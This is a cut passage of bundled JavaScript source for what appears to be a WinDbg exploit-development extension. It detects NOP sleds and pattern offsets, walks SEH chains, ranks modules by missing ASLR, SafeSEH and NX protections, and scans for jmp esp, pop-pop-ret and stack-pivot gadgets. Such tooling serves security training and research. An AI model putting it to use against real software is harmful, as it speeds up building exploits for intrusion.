    const fields = /* @__PURE__ */ new Map();
    for (const line of lines) {
      const match = line.match(/^\s*(BaseAddress|AllocationBase|RegionSize|State|Protect|AllocationProtect|Type):\s+([0-9a-f`]+)/i);
      if (!match) continue;
      const value = parseHexValue(match[2]);
      if (value !== void 0) fields.set(match[1].toLowerCase(), value);
    }
    const asNumber = (key2) => {
      const value = fields.get(key2);
      return value === void 0 ? void 0 : Number(value & BigInt(4294967295));
    };
    return {
      baseAddress: fields.get("baseaddress"),
      allocationBase: fields.get("allocationbase"),
      regionSize: fields.get("regionsize"),
      state: asNumber("state"),
      protection: asNumber("protect"),
      allocationProtection: asNumber("allocationprotect"),
      type: asNumber("type")
    };
  }
  function memoryRegion(address) {
    var _a, _b, _c;
    try {
      const hostAny = host;
      const control = (_c = (_b = (_a = hostAny.namespace) == null ? void 0 : _a.Debugger) == null ? void 0 : _b.Utility) == null ? void 0 : _c.Control;
      const execute = control == null ? void 0 : control.ExecuteCommand;
      if (typeof execute !== "function") throw new Error("WinDbg command execution is unavailable.");
      const result3 = execute.call(control, `!vprot 0x${address.toString(16)}`);
      const raw = parseVprot(toArray(result3).map(String));
      if (raw.protection === void 0 && raw.state === void 0 && raw.type === void 0) {
        throw new Error("WinDbg returned no recognizable memory metadata.");
      }
      return normalizeMemoryRegion(address, raw);
    } catch (error2) {
      const evidence = normalizeMemoryRegion(address, {}, "unavailable");
      evidence.warnings.push(error2 instanceof Error ? error2.message : String(error2));
      return evidence;
    }
  }

  // src/analysis/landing.ts
  var POSITIVE_OBSERVATION_KINDS = /* @__PURE__ */ new Set([
    "nop_sled_detected",
    "repeated_marker_bytes",
    "cyclic_pattern_match",
    "payload_like_bytes",
    "known_payload_prefix",
    "executable_region"
  ]);
  function formatAddressValue2(value) {
    return `0x${value.toString(16).toUpperCase().padStart(16, "0")}`;
  }
  function serializeUnknown(value) {
    if (typeof value === "bigint") return formatAddressValue2(value);
    if (Array.isArray(value)) return value.map(serializeUnknown);
    if (value && typeof value === "object") {
      const out = {};
      for (const [key2, entry] of Object.entries(value)) {
        out[key2] = serializeUnknown(entry);
      }
      return out;
    }
    return value;
  }
  function serializeLandingEvidence(evidence) {
    return {
      address: evidence.address === void 0 ? void 0 : formatAddressValue2(evidence.address),
      memory: evidence.memory === void 0 ? void 0 : serializeMemoryRegionEvidence(evidence.memory),
      bytes: [...evidence.bytes],
      requestedBytes: evidence.requestedBytes,
      observations: evidence.observations.map((item) => ({
        kind: item.kind,
        confidence: item.confidence,
        address: item.address === void 0 ? void 0 : formatAddressValue2(item.address),
        length: item.length,
        details: serializeUnknown(item.details)
      })),
      confidence: evidence.confidence,
      recommendation: evidence.recommendation
    };
  }
  function calculateLandingConfidence(observations) {
    const contributions = observations.filter((item) => POSITIVE_OBSERVATION_KINDS.has(item.kind)).map((item) => Math.max(0, Math.min(1, Number.isFinite(item.confidence) ? item.confidence : 0))).sort((left, right) => left - right);
    if (contributions.length === 0) return 0;
    return Math.max(0, Math.min(1, contributions.reduce((sum, value) => sum + value, 0) / 2));
  }
  function observation(kind, confidence, address, offset, length, details = {}) {
    return { kind, confidence, address: address + BigInt(offset), length, details: __spreadValues({ offset }, details) };
  }
  function repeatedRuns(bytes, minimum = 4) {
    const runs = [];
    for (let start = 0; start < bytes.length; ) {
      let end = start + 1;
      while (end < bytes.length && bytes[end] === bytes[start]) end += 1;
      if (end - start >= minimum) runs.push({ byte: bytes[start], offset: start, length: end - start });
      start = end;
    }
    return runs;
  }
  function analyzeLandingBytes(address, bytes, memory, requestedBytes = bytes.length, disassemblySucceeded = null) {
    const observations = [];
    const runs = repeatedRuns(bytes);
    for (const run of runs) {
      if (run.byte === 144 && run.length >= 8) {
        observations.push(observation("nop_sled_detected", 0.95, address, run.offset, run.length, { byte: run.byte }));
      } else if ([65, 66, 67, 68].includes(run.byte)) {
        observations.push(observation("repeated_marker_bytes", 0.8, address, run.offset, run.length, { byte: run.byte }));
      } else {
        observations.push(observation("repeated_byte_run", 0.45, address, run.offset, run.length, { byte: run.byte }));
      }
    }
    const patternEvidence = analyzePatternEvidence(address, bytes);
    if (patternEvidence.matched) observations.push(observation("cyclic_pattern_match", patternEvidence.confidence, address, Number(patternEvidence.address - address), patternEvidence.matchLength, { pattern: patternEvidence.patternFamily, patternOffset: patternEvidence.patternOffset }));
    for (let offset = 0; offset <= bytes.length - 32; offset += 4) {
      const window = bytes.slice(offset, offset + 32);
      let zeroes = 0;
      let printable = 0;
      for (const byte of window) {
        if (byte === 0) zeroes += 1;
        if (byte >= 32 && byte <= 126) printable += 1;
      }
      if (zeroes <= 1 && printable <= 8) {
        observations.push(observation("payload_like_bytes", 0.4, address, offset, window.length, { zeroes, printable }));
      }
    }
    const prefixes = [
      { name: "x86_cld_call", bytes: [252, 232] },
      { name: "x86_getpc_fnstenv", bytes: [217, 238, 217, 116, 36, 244] }
    ];
    for (const prefix of prefixes) {
      if (prefix.bytes.every((value, index) => bytes[index] === value)) {
        observations.push(observation("known_payload_prefix", 0.65, address, 0, prefix.bytes.length, { prefix: prefix.name }));
      }
    }
    if (memory.readable !== null) observations.push(observation(memory.readable ? "readable_region" : "unreadable_region", 1, address, 0, bytes.length));
    if (memory.executable !== null) observations.push(observation(memory.executable ? "executable_region" : "non_executable_region", 1, address, 0, bytes.length));
    if (disassemblySucceeded !== null) observations.push(observation(disassemblySucceeded ? "disassembly_succeeded" : "disassembly_failed", 0.8, address, 0, Math.min(bytes.length, 16)));
    if (bytes.length < requestedBytes) observations.push(observation(bytes.length === 0 ? "bytes_inaccessible" : "bytes_truncated", 1, address, bytes.length, requestedBytes - bytes.length, { requestedBytes, actualBytes: bytes.length }));
    const positive = observations.filter((item) => POSITIVE_OBSERVATION_KINDS.has(item.kind));
    const confidence = calculateLandingConfidence(observations);
    const recommendation = memory.executable === false ? "Execution from this page will fault; redirect to executable memory or change the staging strategy." : bytes.length === 0 ? "The landing bytes are inaccessible; verify the address and debugger context." : positive.length > 0 ? "The address has payload-like evidence; validate control flow and the complete byte sequence." : "No strong landing signal was found in the sampled bytes.";
    return { address, memory, bytes: Array.from(bytes), requestedBytes, observations, confidence, recommendation, patternEvidence };
  }
  function stackPointer() {
    var _a, _b, _c;
    const thread = host.currentThread;
    const registers = (_b = (_a = thread == null ? void 0 : thread.Registers) == null ? void 0 : _a.User) != null ? _b : thread == null ? void 0 : thread.Registers;
    const names = getPointerSize() === 8 ? ["rsp", "esp"] : ["esp", "rsp"];
    for (const name of names) {
      const value = (_c = registers == null ? void 0 : registers[name]) != null ? _c : registers == null ? void 0 : registers[name.toUpperCase()];
      if (typeof value === "bigint") return value;
      if (typeof value === "number" && Number.isFinite(value)) return BigInt(Math.trunc(value));
      if (typeof value === "string" && /^(0x)?[0-9a-f`]+$/i.test(value)) return BigInt(`0x${value.replace(/^0x/i, "").replace(/`/g, "")}`);
      if (value && typeof value === "object") {
        try {
          const rendered = String(value);
          if (/^(0x)?[0-9a-f`]+$/i.test(rendered)) return BigInt(`0x${rendered.replace(/^0x/i, "").replace(/`/g, "")}`);
        } catch (_error) {
        }
      }
    }
    return void 0;
  }
  function readAvailablePrefix(address, requestedBytes) {
    const complete = tryReadMemory(address, requestedBytes);
    if (complete) return complete;
    let low = 0;
    let high = requestedBytes - 1;
    let available = new Uint8Array();
    while (low <= high) {
      const length = Math.floor((low + high) / 2);
      if (length === 0) {
        low = 1;
        continue;
      }
      const bytes = tryReadMemory(address, length);
      if (bytes) {
        available = bytes;
        low = length + 1;
      } else {
        high = length - 1;
      }
    }
    return available;
  }
  function canDisassemble(address) {
    var _a, _b, _c;
    try {
      const hostAny = host;
      const control = (_c = (_b = (_a = hostAny.namespace) == null ? void 0 : _a.Debugger) == null ? void 0 : _b.Utility) == null ? void 0 : _c.Control;
      if (typeof (control == null ? void 0 : control.ExecuteCommand) !== "function") return null;
      const lines = Array.from(control.ExecuteCommand.call(control, `u 0x${address.toString(16)} L1`)).map(String);
      return lines.some((line) => /\b[0-9a-f`]+\s+[0-9a-f]{2}/i.test(line)) && !lines.some((line) => /memory access error|could not be read|unable to/i.test(line));
    } catch (_error) {
      return null;
    }
  }
  function landing(address, requestedBytes = 64) {
    const target = address != null ? address : stackPointer();
    if (target === void 0) {
      return { bytes: [], requestedBytes, observations: [], confidence: 0, recommendation: "Stack pointer is unavailable; provide an explicit address." };
    }
    const memory = memoryRegion(target);
    const bytes = readAvailablePrefix(target, requestedBytes);
    return analyzeLandingBytes(target, bytes, memory, requestedBytes, canDisassemble(target));
  }

  // src/analysis/seh.ts
  function safeGet(value, key2) {
    if (!value || typeof value !== "object") return void 0;
    try {
      return value[key2];
    } catch (_error) {
      return void 0;
    }
  }
  function safeKeys(value) {
    if (!value || typeof value !== "object") return [];
    try {
      return Object.keys(value);
    } catch (_error) {
      return [];
    }
  }
  function toAddress(value) {
    if (typeof value === "bigint") return value;
    if (typeof value === "number" && Number.isFinite(value)) return BigInt(Math.max(0, Math.trunc(value)));
    if (typeof value === "string") {
      const text = value.trim();
      const embeddedHex = text.match(/0x[0-9a-fA-F]+/);
      if (embeddedHex) return BigInt(embeddedHex[0]);
      if (/^[0-9a-fA-F]+$/.test(text)) return BigInt(`0x${text}`);
    }
    if (value && typeof value === "object") {
      for (const key2 of ["targetLocation", "address", "Address", "Value", "value"]) {
        const parsed = toAddress(safeGet(value, key2));
        if (parsed !== BigInt(0)) return parsed;
      }
      try {
        const valueOf = safeGet(value, "valueOf");
        if (typeof valueOf === "function") {
          const resolved = valueOf.call(value);
          if (resolved !== value) {
            const parsed = toAddress(resolved);
            if (parsed !== BigInt(0)) return parsed;
          }
        }
      } catch (_error) {
      }
      try {
        const toString = safeGet(value, "toString");
        if (typeof toString === "function") return toAddress(toString.call(value));
      } catch (_error) {
      }
    }
    return BigInt(0);
  }
  function signedInteger(value) {
    if (typeof value === "number" && Number.isFinite(value)) return Math.trunc(value);
    if (typeof value === "bigint") return Number(value);
    const text = typeof value === "string" ? value : String(value != null ? value : "");
    const match = text.match(/-?[0-9]+/);
    return match ? parseInt(match[0], 10) : 0;
  }
  function environmentTeb(thread) {
    for (const environment of [safeGet(thread, "Environment"), safeGet(thread, "NativeEnvironment")]) {
      const block = safeGet(environment, "EnvironmentBlock");
      if (!block || typeof block !== "object") continue;
      const direct = toAddress(safeGet(block, "Self"));
      if (direct !== BigInt(0)) return direct;
      const ntTib = safeGet(block, "NtTib");
      const nativeSelf = toAddress(safeGet(ntTib, "Self"));
      const wowOffset = signedInteger(safeGet(block, "WowTebOffset"));
      if (nativeSelf !== BigInt(0) && wowOffset !== 0) return nativeSelf + BigInt(wowOffset);
      if (nativeSelf !== BigInt(0)) return nativeSelf;
    }
    return BigInt(0);
  }
  function candidates(value, depth = 0) {
    if (depth > 2 || value === null || value === void 0) return [];
    const found = /* @__PURE__ */ new Set();
    const direct = toAddress(value);
    if (direct !== BigInt(0)) found.add(direct);
    if (typeof value === "object") {
      for (const key2 of safeKeys(value)) {
        for (const item of candidates(safeGet(value, key2), depth + 1)) found.add(item);
      }
    }
    return [...found];
  }
  function looksLikeTeb32(address, reader) {
    try {
      if (address < BigInt(4096) || reader(address + BigInt(24), 4) !== address) return false;
      const head = reader(address, 4);
      return head !== BigInt(0) && head !== BigInt(4294967295);
    } catch (_error) {
      return false;
    }
  }
  function resolveTeb32Address(thread, reader = readPointer) {
    const fromEnvironment = environmentTeb(thread);
    if (fromEnvironment !== BigInt(0)) return fromEnvironment;
    for (const key2 of ["Teb", "Teb32", "TebAddress", "Wow64Teb", "Wow64Teb32"]) {
      const parsed = toAddress(safeGet(thread, key2));
      if (parsed !== BigInt(0)) return parsed;
    }
    for (const key2 of safeKeys(thread)) {
      if (/teb/i.test(key2)) {
        const parsed = toAddress(safeGet(thread, key2));
        if (parsed !== BigInt(0)) return parsed;
      }
    }
    return candidates(thread).find((candidate) => looksLikeTeb32(candidate, reader));
  }
  function walkSehRecords(teb, maxRecords = 64, reader = readPointer) {
    const records = [];
    let node;
    try {
      node = reader(teb, 4);
    } catch (error2) {
      const message = error2 instanceof Error ? error2.message : String(error2);
      return {
        records,
        warning: `Could not read the SEH chain head at 0x${teb.toString(16).toUpperCase()}: ${message}`,
        stoppedAtGuard: false
      };
    }
    while (node !== BigInt(4294967295) && records.length < maxRecords) {
      try {
        const next = reader(node, 4);
        const handler = reader(node + BigInt(4), 4);
        records.push({ node, next, handler });
        node = next;
      } catch (error2) {
        const message = error2 instanceof Error ? error2.message : String(error2);
        return {
          records,
          warning: `SEH walk stopped at unreadable record 0x${node.toString(16).toUpperCase()}: ${message}`,
          stoppedAtGuard: false
        };
      }
    }
    return {
      records,
      stoppedAtGuard: node !== BigInt(4294967295)
    };
  }
  function readSehRecords(teb, maxRecords = 64, reader = readPointer) {
    return walkSehRecords(teb, maxRecords, reader).records;
  }

  // src/commands/modules.ts
  var IMAGE_DLLCHARACTERISTICS_DYNAMIC_BASE = 64;
  var IMAGE_DLLCHARACTERISTICS_NX_COMPAT = 256;
  function parseBigIntString2(value) {
    const text = value.trim();
    if (/^0x[0-9a-fA-F]+$/.test(text)) {
      return BigInt(text);
    }
    if (/^[0-9a-fA-F]+$/.test(text)) {
      return BigInt(`0x${text}`);
    }
    if (/^[0-9]+$/.test(text)) {
      return BigInt(text);
    }
    return BigInt(0);
  }
  function toBigInt2(value) {
    if (typeof value === "bigint") {
      return value;
    }
    if (typeof value === "number") {
      return BigInt(Math.max(0, Math.trunc(value)));
    }
    if (typeof value === "string") {
      return parseBigIntString2(value);
    }
    if (value && typeof value === "object") {
      const valueOf = value.valueOf;
      if (typeof valueOf === "function") {
        const resolved = valueOf.call(value);
        if (resolved !== value) {
          const parsed = toBigInt2(resolved);
          if (parsed !== BigInt(0)) {
            return parsed;
          }
        }
      }
      const asString = value.toString;
      if (typeof asString === "function") {
        return parseBigIntString2(asString.call(value));
      }
    }
    return BigInt(0);
  }
  function asArray2(value) {
    if (Array.isArray(value)) {
      return value;
    }
    if (value && typeof value[Symbol.iterator] === "function") {
      try {
        return Array.from(value);
      } catch (_error) {
        return [];
      }
    }
    return [];
  }
  function parseSafeSeh(base, pe, optionalHeaderMagic) {
    if (optionalHeaderMagic !== 267) {
      return "unknown";
    }
    try {
      const optionalHeaderOffset = pe + BigInt(24);
      const dataDirectoryOffset = optionalHeaderOffset + BigInt(96);
      const loadConfigRva = readUint32LE(dataDirectoryOffset + BigInt(8 * 10));
      const loadConfigSize = readUint32LE(dataDirectoryOffset + BigInt(8 * 10 + 4));
      if (loadConfigRva === 0 || loadConfigSize === 0) {
        return "disabled";
      }
      const loadConfig = base + BigInt(loadConfigRva);
      const sehTable = readUint32LE(loadConfig + BigInt(64));
      const sehCount = readUint32LE(loadConfig + BigInt(68));
      if (sehTable !== 0 && sehCount > 0) {
        return "enabled";
      }
      return "disabled";
    } catch (_error) {
      return "unknown";
    }
  }
  function listModulesWithMitigations(filter) {
    const process = host.currentProcess;
    const modules = asArray2(process == null ? void 0 : process.Modules);
    const listed = modules.map((entry) => {
      var _a, _b, _c, _d, _e;
      const module = entry;
      const name = (_a = module.Name) != null ? _a : "<unknown>";
      const path = (_b = module.Path) != null ? _b : name;
      const base = toBigInt2((_d = (_c = module.BaseAddress) != null ? _c : module.Base) != null ? _d : module.Address);
      let size = toBigInt2((_e = module.Size) != null ? _e : module.Length);
      const end = toBigInt2(module.EndAddress);
      if (size === BigInt(0) && end > base) {
        size = end - base;
      }
      let characteristics = 0;
      let dllCharacteristics = 0;
      let aslr = "unknown";
      let nxcompat = "unknown";
      let safeseh = "unknown";
      let preferredBase = base;
      try {
        const mz = readUint16LE(base);
        if (mz === 23117) {
          const peOffset = readUint32LE(base + BigInt(60));
          const pe = base + BigInt(peOffset);
          const sig = readUint32LE(pe);
          if (sig === 17744) {
            characteristics = readUint16LE(pe + BigInt(22));
            const optionalHeaderMagic = readUint16LE(pe + BigInt(24));
            dllCharacteristics = readUint16LE(pe + BigInt(94));
            if (optionalHeaderMagic === 267) {
              preferredBase = BigInt(readUint32LE(pe + BigInt(52)));
            }
            aslr = (dllCharacteristics & IMAGE_DLLCHARACTERISTICS_DYNAMIC_BASE) !== 0 ? "enabled" : "disabled";
            nxcompat = (dllCharacteristics & IMAGE_DLLCHARACTERISTICS_NX_COMPAT) !== 0 ? "enabled" : "disabled";
            safeseh = parseSafeSeh(base, pe, optionalHeaderMagic);
          }
        }
      } catch (_error) {
      }
      const system = path.toLowerCase().includes("\\windows\\system32");
      return {
        name,
        path,
        base,
        size,
        characteristics,
        dllCharacteristics,
        aslr,
        nxcompat,
        safeseh,
        system,
        preferredBase
      };
    }).filter((item) => {
      if (!filter) {
        return true;
      }
      const needle = filter.toLowerCase();
      return item.name.toLowerCase().includes(needle) || item.path.toLowerCase().includes(needle);
    }).sort((a, b) => a.base < b.base ? -1 : 1);
    return listed;
  }
  function findModuleByAddress(address) {
    return listModulesWithMitigations().find((module) => {
      const start = module.base;
      const end = module.base + module.size;
      return address >= start && address < end;
    });
  }
  function createModulesCommand() {
    return {
      name: "modules",
      description: "Enumerate modules and mitigation states.",
      usage: "dx @$osed().modules(filter?)",
      examples: ["dx @$osed().modules()", 'dx @$osed().modules("kernel32")'],
      schema: {
        filter: { type: "string" }
      },
      execute(options) {
        const modules = listModulesWithMitigations(options.filter);
        const pointerSize = getPointerSize();
        section("Modules");
        table(
          [
            { key: "name", header: "Module", width: 20 },
            { key: "base", header: "Base", width: 18 },
            { key: "size", header: "Size", width: 10 },
            { key: "aslr", header: "ASLR", width: 8 },
            { key: "nxcompat", header: "NX_COMPAT", width: 10 },
            { key: "safeseh", header: "SafeSEH", width: 8 },
            { key: "system", header: "System", width: 8 }
          ],
          modules.map((module) => ({
            name: module.name,
            base: formatAddress(module.base, pointerSize),
            size: `0x${module.size.toString(16).toUpperCase()}`,
            aslr: module.aslr,
            nxcompat: module.nxcompat,
            safeseh: module.safeseh,
            system: module.system ? "yes" : "no"
          }))
        );
        whyItMatters("Mitigation triage identifies practical modules for reliable exploitation paths.");
        return {
          command: "modules",
          args: options,
          success: true,
          findings: modules,
          warnings: [],
          errors: []
        };
      }
    };
  }

  // src/core/exploit_strategy_advisor.ts
  function adviseExploitStrategy(evidence) {
    var _a;
    const recommendations = [];
    const stale = [evidence.instructionPointerControlled, evidence.stackControlled, evidence.landingRegionExecutable, evidence.depEnabled, evidence.aslrEnabled].some((item) => item.targetId !== void 0 && evidence.currentTargetId !== void 0 && item.targetId !== evidence.currentTargetId);
    if (stale) {
      return [{
        strategy: "Refresh exploitation evidence",
        rationale: "Evidence belongs to a different target instance and must not guide this assessment.",
        confidence: "unknown",
        nextCommands: ["triage"]
      }];
    }
    if (evidence.instructionPointerControlled.value !== true) {
      recommendations.push({
        strategy: evidence.instructionPointerControlled.value === false ? "Establish instruction-pointer control" : "Inspect crash control evidence",
        rationale: evidence.instructionPointerControlled.value === false ? "Observed evidence does not demonstrate instruction-pointer control." : "Instruction-pointer control is unknown.",
        confidence: evidence.instructionPointerControlled.value === false ? "observed" : "unknown",
        nextCommands: ["triage", "findmsp", "landing"]
      });
      return recommendations;
    }
    if (evidence.landingRegionExecutable.value === true) {
      recommendations.push({
        strategy: "Investigate direct execution",
        rationale: "The intended landing region is observed executable; control-flow reachability remains unverified.",
        confidence: "inferred",
        nextCommands: ["landing", "badchars", "find_ptr"]
      });
    } else if (evidence.landingRegionExecutable.value === false) {
      if (((_a = evidence.executableAlternativeAvailable) == null ? void 0 : _a.value) === true) {
        recommendations.push({
          strategy: "Evaluate an executable landing alternative",
          rationale: "The current landing region is observed non-executable, while an executable alternative was observed.",
          confidence: "inferred",
          nextCommands: ["landing", "code_caves", "find_ptr"]
        });
      } else {
        recommendations.push({
          strategy: "Investigate executable landing regions",
          rationale: "The current landing region is observed non-executable; direct execution there would violate its protection.",
          confidence: "observed",
          nextCommands: ["code_caves"]
        });
        recommendations.push({
          strategy: "Evaluate protection-changing techniques",
          rationale: "A DEP bypass may be relevant only if no viable executable landing region is established.",
          confidence: "inferred",
          nextCommands: ["rop.scan_live", "rop.capabilities"]
        });
      }
    } else {
      recommendations.push({
        strategy: "Inspect landing memory protection",
        rationale: "The execution permission of the intended landing region is unknown.",
        confidence: "unknown",
        nextCommands: ["memory", "landing"]
      });
    }
    if (evidence.aslrEnabled.value === true) {
      recommendations.push({
        strategy: "Validate address stability",
        rationale: "ASLR is observed enabled; usable target addresses require module-mapping evidence.",
        confidence: "observed",
        nextCommands: ["modules", "sc.modules"]
      });
    }
    if (evidence.corpusStatus === "inactive" || evidence.corpusStatus === "absent") {
      recommendations.push({
        strategy: "Treat ROP capability as unestablished",
        rationale: evidence.corpusStatus === "inactive" ? "The imported corpus is inactive until validation against the live target succeeds." : "No active gadget corpus has been observed.",
        confidence: "observed",
        nextCommands: evidence.corpusStatus === "inactive" ? ["rop.corpus.validate"] : ["rop.scan_live"]
      });
    }
    return recommendations;
  }

  // src/logic/controlled_region.ts
  function findByteRuns(buffer, byte, maxRuns) {
    const runs = [];
    for (let start = 0; start < buffer.length; ) {
      if (buffer[start] !== byte) {
        start += 1;
        continue;
      }
      let end = start + 1;
      while (end < buffer.length && buffer[end] === byte) end += 1;
      runs.push({ start, end, byte });
      if (runs.length >= maxRuns) break;
      start = end;
    }
    return runs;
  }
  function repeatedByteRunAtStart(buffer, minimumLength = 16) {
    if (buffer.length === 0) return void 0;
    const [run] = findByteRuns(buffer, buffer[0], 1);
    return run && run.start === 0 && run.end >= minimumLength ? run : void 0;
  }

  // src/commands/triage.ts
  function safeGet2(value, key2) {
    if (!value || typeof value !== "object") {
      return void 0;
    }
    try {
      return value[key2];
    } catch (_error) {
      return void 0;
    }
  }
  function safeKeys2(value) {
    if (!value || typeof value !== "object") {
      return [];
    }
    try {
      return Object.keys(value);
    } catch (_error) {
      return [];
    }
  }
  function toBigInt3(value) {
    if (typeof value === "bigint") {
      return value;
    }
    if (typeof value === "number" && Number.isFinite(value) && value >= 0) {
      return BigInt(Math.trunc(value));
    }
    if (typeof value === "string") {
      const text = value.trim();
      if (/^0x[0-9a-fA-F]+$/.test(text)) {
        return BigInt(text);
      }
      if (/^[0-9a-fA-F]+$/.test(text)) {
        return BigInt(`0x${text}`);
      }
      if (/^[0-9]+$/.test(text)) {
        return BigInt(text);
      }
    }
    if (value && typeof value === "object") {
      const nested = ["value", "Value", "address", "Address", "targetLocation"];
      for (const key2 of nested) {
        const parsed = toBigInt3(safeGet2(value, key2));
        if (parsed !== void 0) {
          return parsed;
        }
      }
      try {
        const valueOf = safeGet2(value, "valueOf");
        if (typeof valueOf === "function") {
          const resolved = valueOf.call(value);
          if (resolved !== value) {
            const parsed = toBigInt3(resolved);
            if (parsed !== void 0) {
              return parsed;
            }
          }
        }
      } catch (_error) {
      }
      try {
        const asString = safeGet2(value, "toString");
        if (typeof asString === "function") {
          const str = asString.call(value);
          if (typeof str === "string" && str !== "[object Object]") {
            return toBigInt3(str);
          }
        }
      } catch (_error) {
      }
    }
    return void 0;
  }
  function readRegisters(pointerSize) {
    var _a;
    const thread = host.currentThread;
    const regsRoot = safeGet2(thread, "Registers");
    const userRegs = (_a = safeGet2(regsRoot, "User")) != null ? _a : regsRoot;
    const all = [];
    for (const key2 of safeKeys2(userRegs)) {
      const parsed = toBigInt3(safeGet2(userRegs, key2));
      if (parsed !== void 0) {
        all.push({ name: key2, value: parsed });
      }
    }
    const pick2 = (...names) => {
      for (const candidate of names) {
        const found = all.find((entry) => entry.name.toLowerCase() === candidate.toLowerCase());
        if (found) {
          return found;
        }
      }
      return void 0;
    };
    const ip = pointerSize === 8 ? pick2("rip", "eip") : pick2("eip", "rip");
    const sp = pointerSize === 8 ? pick2("rsp", "esp") : pick2("esp", "rsp");
    const ex = pick2("exceptioncode", "exception", "lastExceptionCode");
    return {
      ip: ip == null ? void 0 : ip.value,
      ipName: ip == null ? void 0 : ip.name,
      sp: sp == null ? void 0 : sp.value,
      spName: sp == null ? void 0 : sp.name,
      exceptionCode: ex == null ? void 0 : ex.value,
      all
    };
  }
  function findOffset(raw, maxLen) {
    if (raw === void 0) {
      return void 0;
    }
    const low = Number(raw & BigInt(4294967295));
    const candidates2 = [
      { kind: "msf", haystack: generateMsfPattern(Math.min(maxLen, 20280)) },
      { kind: "cyclic", haystack: generateCyclicPattern(Math.max(maxLen, 2e4)) }
    ];
    for (const candidate of candidates2) {
      const needle = decodeOffsetNeedle(low);
      const offset = candidate.haystack.indexOf(needle);
      if (offset >= 0) {
        return { kind: candidate.kind, offset };
      }
    }
    return void 0;
  }
  function isInstructionPointerControlled(evidence) {
    if (evidence.patternMatched) {
      return true;
    }
    if (evidence.ip === void 0) {
      return false;
    }
    if (evidence.exceptionCode === BigInt(3221225477)) {
      return true;
    }
    return evidence.ipBackedByModule === false;
  }
  function landingCandidateAddresses(evidence) {
    const candidateKinds = /* @__PURE__ */ new Set(["nop_sled_detected", "payload_like_bytes"]);
    const addresses = evidence.observations.filter((item) => candidateKinds.has(item.kind) && item.address !== void 0).map((item) => item.address);
    return [...new Set(addresses.map(String))].map(BigInt).sort((a, b) => a < b ? -1 : a > b ? 1 : 0).slice(0, 5);
  }
  function scoreModule(module) {
    let score = 0;
    if (!module.system) score += 25;
    if (module.aslr === "disabled") score += 35;
    if (module.nxcompat === "disabled") score += 10;
    if (module.safeseh === "disabled") score += 30;
    return score;
  }
  function moduleLabel(name) {
    var _a;
    return (_a = name.split(/[\\/]/).filter(Boolean).pop()) != null ? _a : name;
  }
  var TRIAGE_ASLR_TAIL_LIMIT = 6;
  function selectTriageModules(scored) {
    const ranked = [...scored].sort((a, b) => b.score - a.score);
    return [
      ...ranked.filter((item) => item.aslr === "disabled"),
      ...ranked.filter((item) => item.aslr !== "disabled").slice(0, TRIAGE_ASLR_TAIL_LIMIT)
    ];
  }
  function scanGadgets(pointerSize, moduleFilter) {
    const fmt = (address) => {
      const mod = findModuleByAddress(address);
      if (!mod) {
        return formatAddress(address, getPointerSize());
      }
      const delta = address - mod.base;
      return `${moduleLabel(mod.name)}+0x${delta.toString(16).toUpperCase()}`;
    };
    const jmpHits = scanPattern({ module: moduleFilter, executableOnly: true, maxResults: 12, chunkSize: 16384 }, Uint8Array.from([255, 228])).hits;
    const callHits = scanPattern({ module: moduleFilter, executableOnly: true, maxResults: 12, chunkSize: 16384 }, Uint8Array.from([255, 212])).hits;
    const pprHits = [];
    if (pointerSize === 4) {
      for (let a = 88; a <= 95 && pprHits.length < 12; a += 1) {
        for (let b = 88; b <= 95 && pprHits.length < 12; b += 1) {
          const hits = scanPattern(
            { module: moduleFilter, executableOnly: true, maxResults: Math.max(0, 12 - pprHits.length), chunkSize: 16384 },
            Uint8Array.from([a, b, 195])
          ).hits;
          pprHits.push(...hits);
        }
      }
    }
    const pivotPatterns = pointerSize === 8 ? [
      Uint8Array.from([72, 148, 195]),
      Uint8Array.from([84, 195]),
      Uint8Array.from([72, 137, 236, 195]),
      Uint8Array.from([72, 137, 196, 195])
    ] : [Uint8Array.from([148, 195]), Uint8Array.from([84, 195]), Uint8Array.from([139, 229, 195])];
    const pivotHits = [];
    for (const pattern of pivotPatterns) {
      const hits = scanPattern(
        { module: moduleFilter, executableOnly: true, maxResults: Math.max(0, 12 - pivotHits.length), chunkSize: 16384 },
        pattern
      ).hits;
      pivotHits.push(...hits);
      if (pivotHits.length >= 12) {
        break;
      }
    }
    const uniq = (values) => [...new Set(values.map((v) => v.toString()))].map((v) => BigInt(v)).sort((left, right) => {
      const rank = (address) => {
        var _a;
        return ((_a = findModuleByAddress(address)) == null ? void 0 : _a.aslr) === "disabled" ? 0 : 1;
      };
      return rank(left) - rank(right) || (left < right ? -1 : left > right ? 1 : 0);
    });
    return {
      jmp: uniq(jmpHits).slice(0, 5).map(fmt),
      call: uniq(callHits).slice(0, 5).map(fmt),
      ppr: uniq(pprHits).slice(0, 5).map(fmt),
      pivots: uniq(pivotHits).slice(0, 5).map(fmt)
    };
  }
  function readSehPreview(pointerSize) {
    if (pointerSize !== 4) {
      return { overwritten: "unknown", warning: "SEH overwrite analysis is x86-only." };
    }
    const tebCandidate = resolveTeb32Address(host.currentThread);
    if (!tebCandidate) {
      return { overwritten: "unknown", warning: "TEB unavailable for SEH walk." };
    }
    try {
      const first = readSehRecords(tebCandidate, 1)[0];
      if (!first) {
        return { overwritten: "no", warning: "SEH chain is empty." };
      }
      const { next, handler } = first;
      const mod = findModuleByAddress(handler);
      const overwritten = mod ? "no" : "yes";
      return { overwritten, next, handler };
    } catch (error2) {
      const msg = error2 instanceof Error ? error2.message : String(error2);
      return { overwritten: "unknown", warning: `SEH read failed: ${msg}` };
    }
  }
  function quickBadcharScan(bytes, badchars) {
    if (!bytes) {
      return [];
    }
    return badchars.map((byte) => {
      let count = 0;
      let first;
      for (let i = 0; i < bytes.length; i += 1) {
        if (bytes[i] === byte) {
          count += 1;
          if (first === void 0) {
            first = i;
          }
        }
      }
      return { byte, count, first };
    });
  }
  function strategyEvidence(value, source) {
    return { value, source, observedAt: Date.now() };
  }
  function renderStrategyAssessment(pointerSize, ipControlled, landingEvidence, stackExecutable, depEnforced, modules, patternOffset) {
    var _a;
    const evidence = {
      instructionPointerControlled: strategyEvidence(ipControlled, ipControlled ? "pattern match or crash state" : "crash state"),
      stackControlled: strategyEvidence(landingEvidence.observations.some((item) => item.kind === "cyclic_pattern_match"), "landing analysis"),
      landingRegionExecutable: strategyEvidence(stackExecutable, ((_a = landingEvidence.memory) == null ? void 0 : _a.source) === "vprot" ? "VirtualQuery" : "memory protection unavailable"),
      depEnabled: strategyEvidence(depEnforced, depEnforced === null ? "unknown" : "stack protection observation"),
      aslrEnabled: strategyEvidence(null, "not assessed by triage strategy snapshot"),
